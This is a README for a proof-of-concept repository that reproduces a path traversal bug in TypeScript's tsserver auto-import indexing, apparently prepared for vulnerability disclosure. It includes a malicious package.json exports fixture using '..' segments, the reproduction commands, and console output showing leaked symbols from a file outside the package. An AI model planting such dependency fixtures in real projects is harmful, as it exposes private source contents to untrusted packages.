# TypeScript tsserver Auto-Import Wildcard Exports Traversal PoC

This is a minimal standalone reproduction for a TypeScript `tsserver` package-json auto-import indexing issue.

## Summary

Normal TypeScript module resolution rejects wildcard `package.json` `exports` targets that contain traversal path segments such as `..`.

The `tsserver` package-json auto-import provider handles wildcard export entrypoints through a different path. In the vulnerable path, the wildcard target is expanded and passed to `readDirectory()` without equivalent traversal or containment validation. A malicious dependency can cause `tsserver` to index TypeScript files outside the dependency package boundary and expose exported metadata through completion results and completion details.

This PoC demonstrates that normal module resolution rejects the malicious export target, while the auto-import provider still indexes `victim-project/private/secret.ts` and returns exported symbols, literal types, JSDoc text, file paths, and auto-import code actions.

## Tested TypeScript Version

```text
Commit: 050880ce59e30b356b686bd3144efe24f875ebc8
TypeScript Version: 6.0.3
```

The PoC can run against either:

1. a local TypeScript repository build via `TYPESCRIPT_REPO`, or
2. a local installed `typescript` package in this PoC repository.

## Repository Structure

```text
typescript-autoimport-traversal-poc/
├── README.md
├── repro-autoimport-traversal.js
├── package.json
├── .gitignore
└── victim-project/
    ├── package.json
    ├── tsconfig.json
    ├── src/
    │   └── app.ts
    ├── private/
    │   └── secret.ts
    └── node_modules/
        └── evil-pkg/
            └── package.json
```

The committed `victim-project/node_modules/evil-pkg/package.json` is intentional. It is the minimal malicious dependency fixture required for the reproduction. No large dependencies or build artifacts are committed.

## Malicious Dependency

`victim-project/node_modules/evil-pkg/package.json` contains:

```json
{
  "name": "evil-pkg",
  "version": "1.0.0",
  "exports": {
    "./*": "./../../private/*.ts"
  }
}
```

`victim-project/private/secret.ts` is outside `victim-project/node_modules/evil-pkg` and outside the configured `tsconfig.json` include set.

## Reproduction Steps

### Option A: Run against a local TypeScript repository build

From this PoC repository:

```powershell
$env:TYPESCRIPT_REPO = "D:\TypeScript"
node .\repro-autoimport-traversal.js
```

On bash-like shells:

```bash
TYPESCRIPT_REPO=/path/to/TypeScript node ./repro-autoimport-traversal.js
```

The TypeScript repository should already be built so that `built/local/tsserverlibrary.js` exists.

### Option B: Run against an installed TypeScript package

```bash
npm install
npm run repro
```

This installs TypeScript locally in the PoC repository. The installed root `node_modules` directory is ignored and should not be committed.

## Expected Behavior

Traversal export targets should be rejected consistently by both:

1. normal module resolution, and
2. `tsserver` package-json auto-import indexing.

The auto-import provider should not index files outside the malicious dependency package directory.

## Actual Behavior

Normal module resolution rejects the traversal export target:

```text
resolveModuleName("evil-pkg/secret"): undefined
```

However, the package-json auto-import provider indexes the out-of-package private file and exposes completion details from it.

## Exact Console Output

```text
=== Environment ===
TypeScript version: 6.0.3
tsserverlibrary: D:\TypeScript\built\local\tsserverlibrary.js
victim root: D:\TypeScript\msrc-tsserver-autoimport-traversal-poc\victim-project
malicious package dir: D:\TypeScript\msrc-tsserver-autoimport-traversal-poc\victim-project\node_modules\evil-pkg
private file: D:\TypeScript\msrc-tsserver-autoimport-traversal-poc\victim-project\private\secret.ts

=== Direct readDirectory escape check ===
D:/TypeScript/msrc-tsserver-autoimport-traversal-poc/victim-project/private/secret.ts

=== Normal module resolution ===
resolveModuleName("evil-pkg/secret"): undefined

=== Auto-import provider indexing ===
D:/TypeScript/msrc-tsserver-autoimport-traversal-poc/victim-project/private/secret.ts

=== Completion leakage ===
{
  "context": "value expression",
  "name": "LEAKED_SECRET_SYMBOL",
  "source": "../private/secret",
  "isPackageJsonImport": true,
  "fileName": "D:/TypeScript/msrc-tsserver-autoimport-traversal-poc/victim-project/private/secret.ts",
  "display": "const LEAKED_SECRET_SYMBOL: \"POC_LITERAL_SECRET_from_outside_the_dependency_package\"",
  "documentation": "POC_COMMENT_SECRET_from_outside_the_dependency_package",
  "codeAction": "Add import from \"../private/secret\"",
  "importText": "import { LEAKED_SECRET_SYMBOL } from \"../private/secret\"\r\n\r\n"
}
{
  "context": "type position",
  "name": "LEAKED_SECRET_TYPE",
  "source": "../private/secret",
  "isPackageJsonImport": true,
  "fileName": "D:/TypeScript/msrc-tsserver-autoimport-traversal-poc/victim-project/private/secret.ts",
  "display": "type LEAKED_SECRET_TYPE = {\n    token: \"POC_TYPE_LITERAL_SECRET_from_outside_the_dependency_package\";\n}",
  "documentation": "",
  "codeAction": "Add import from \"../private/secret\"",
  "importText": "import { LEAKED_SECRET_TYPE } from \"../private/secret\"\r\n\r\n"
}

=== Result ===
VULNERABLE: normal resolution rejected the traversal export, but tsserver auto-import indexed and exposed the out-of-package private file.
```

Note: absolute paths in the output will differ depending on where the PoC is checked out and which TypeScript build/package is used.

## Why This Repository Is Minimal

This repository contains only the reproduction harness and the smallest victim project needed to demonstrate the behavior. It intentionally does not include the full TypeScript source tree, build artifacts, or large dependency directories.
